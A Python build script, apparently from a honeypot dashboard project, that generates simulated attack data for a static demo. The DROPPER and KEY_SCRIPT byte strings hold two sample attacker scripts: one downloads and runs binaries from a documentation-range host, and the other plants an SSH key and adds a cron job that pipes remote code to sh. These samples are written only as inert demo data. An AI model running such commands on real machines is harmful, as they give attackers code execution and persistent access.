"""Record the API's answers on simulated data, for the static demo on GitHub Pages.

    (cd dashboard && npm run build:demo)
    python scripts/build_demo.py dashboard/dist-demo/demo
    cd dashboard && npm run preview:demo

The demo has no server. ``dashboard/src/lib/demo.ts`` answers the same URLs from these files,
so the pages are the real dashboard. Only simulator data goes in: documentation IP ranges
(RFC 5737) and made-up providers, never a real capture.
"""

from __future__ import annotations

import argparse
import hashlib
import json
import tempfile
import time
import uuid
from dataclasses import replace
from pathlib import Path

from fastapi.testclient import TestClient

from beeflag.api import create_app
from beeflag.config import load_settings
from beeflag.simulate import SENSOR, TEST_NETS, Simulator
from beeflag.store import Store

RANGES = ("1h", "24h", "7d", "30d", "all")
# endpoint -> the "limit" values the pages ask for (None = the endpoint has no limit)
STATS = {
    "/api/overview": (None,), "/api/timeline": (None,), "/api/heatmap": (None,),
    "/api/geo": (None,), "/api/asns": (8,), "/api/credentials": (8, 15),
    "/api/commands": (8, 25), "/api/http/stats": (8, 12),
}
EVENTS = 1500

DROPPER = b"""#!/bin/sh
# demo sample written by scripts/build_demo.py, not a real capture
cd /tmp || cd /var/run || cd /mnt
for a in x86 mips arm7; do
  wget -q http://203.0.113.66/bins/$a -O .s || curl -so .s http://203.0.113.66/bins/$a
  chmod 777 .s; ./.s ssh.$a; rm -f .s
done
"""
KEY_SCRIPT = b"""#!/bin/bash
# demo sample written by scripts/build_demo.py, not a real capture
mkdir -p ~/.ssh && chmod 700 ~/.ssh
echo "ssh-rsa AAAAB3NzaC1yc2EDEMOKEYDEMOKEYDEMOKEY demo@example.com" >> ~/.ssh/authorized_keys
(crontab -l; echo "*/5 * * * * curl -s http://198.51.100.23/k.sh | sh") | crontab -
"""


def add_samples(store: Store, data_dir: Path) -> None:
    """The simulator uploads nothing, so give the "Captured files" page two inert scripts."""
    folder = data_dir / "samples"
    folder.mkdir(parents=True, exist_ok=True)
    attackers = [r[0] for r in store.conn.execute(
        "SELECT src_ip FROM ssh_sessions WHERE login_success = 1 GROUP BY src_ip"
        " ORDER BY MAX(started_at) DESC LIMIT 5")]
    now = time.time()
    for n, ip in enumerate(attackers):
        path, data = [("/tmp/.s.sh", DROPPER), ("/var/tmp/k.sh", KEY_SCRIPT)][n % 2]
        sha256 = hashlib.sha256(data).hexdigest()
        (folder / sha256).write_bytes(data)
        base = (uuid.uuid4().hex, SENSOR, ip, 40000 + n)
        ts = now - 55 + 11 * n  # after the last simulated visit, so ids stay in time order
        store.record_ssh_connect(*base, ts=ts)
        store.record_ssh_client_version(*base, "SSH-2.0-Go", ts=ts)
        store.record_ssh_auth(*base, method="password", username="root", password="123456",
                              success=True, ts=ts + 1)
        store.record_ssh_upload(*base, path=path, size=len(data), sha256=sha256, method="scp",
                                command=f"scp -t {path}", ts=ts + 2)
        store.record_ssh_disconnect(*base, ts=ts + 3)


def build(out: Path, days: float, per_day: int, actors: int, seed: int) -> None:
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
        settings = replace(load_settings(), data_dir=Path(tmp), dashboard_dir=Path(tmp),
                           dashboard_password=None, geoip_auto_update=False)
        store = Store(settings.db_path)
        simulator = Simulator(store, seed=seed, actors=actors)
        simulator.backfill(days=days, visits_per_day=per_day)
        add_samples(store, settings.data_dir)
        generated = time.time()

        with TestClient(create_app(settings, enrich=False)) as client:
            def get(path: str, **params):
                response = client.get(path, params=params)
                response.raise_for_status()
                return response.json()

            def pages(path: str) -> list[dict]:
                items, page = [], 1
                while True:
                    result = get(path, page=page, page_size=200)
                    items += result["items"]
                    if len(items) >= result["total"]:
                        return items
                    page += 1

            stats = {"/api/meta": get("/api/meta")}
            for path, limits in STATS.items():
                for name in RANGES:
                    for limit in limits:
                        params = {"range": name} | ({"limit": limit} if limit else {})
                        key = path + "?" + "&".join(f"{k}={params[k]}" for k in sorted(params))
                        stats[key] = get(path, **params)

            events, before = [], None
            while len(events) < EVENTS:
                result = get("/api/events", limit=500, **({"before_id": before} if before else {}))
                events += result["items"]
                before = result["next_before_id"]
                if before is None:
                    break

            samples = get("/api/samples", limit=500)
            lists = {
                "sessions": pages("/api/sessions"), "ips": pages("/api/ips"),
                "http": pages("/api/http/requests"), "events": events, "samples": samples,
            }
            details = {
                "sessions": {s["id"]: get(f"/api/sessions/{s['id']}") for s in lists["sessions"]},
                "ips": {i["ip"]: get(f"/api/ips/{i['ip']}") for i in lists["ips"]},
                "http": {str(h["id"]): get(f"/api/http/requests/{h['id']}")
                         for h in lists["http"]},
                "samples": {h: get(f"/api/samples/{h}")
                            for h in {s["sha256"] for s in samples["items"]}},
            }
            blocklist = client.get("/api/blocklist.txt", params={"days": 30}).text
        store.conn.close()

    foreign = [i["ip"] for i in lists["ips"] if not i["ip"].startswith(TEST_NETS)]
    if foreign:
        raise SystemExit(f"refusing to publish non-documentation addresses: {foreign[:5]}")

    out.mkdir(parents=True, exist_ok=True)
    # Sessions are the biggest part: one file per first hex digit keeps a click small.
    by_digit = {d: {} for d in "0123456789abcdef"}
    for sid, session in details.pop("sessions").items():
        by_digit[sid[0]][sid] = session
    files = {"stats": stats, "lists": lists}
    files |= {f"detail-{kind}": found for kind, found in details.items()}
    files |= {f"detail-sessions-{d}": found for d, found in by_digit.items()}
    for name, data in files.items():
        file = out / f"{name}.json"
        file.write_text(json.dumps({"generated": generated, "data": data},
                                   separators=(",", ":")), encoding="utf-8")
        print(f"{file}: {file.stat().st_size / 1e6:.1f} MB")
    (out / "blocklist.txt").write_text(blocklist, encoding="utf-8")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("out", type=Path)
    parser.add_argument("--days", type=float, default=14)
    parser.add_argument("--per-day", type=int, default=200)
    parser.add_argument("--actors", type=int, default=400)
    parser.add_argument("--seed", type=int, default=7)
    args = parser.parse_args()
    build(args.out, args.days, args.per_day, args.actors, args.seed)
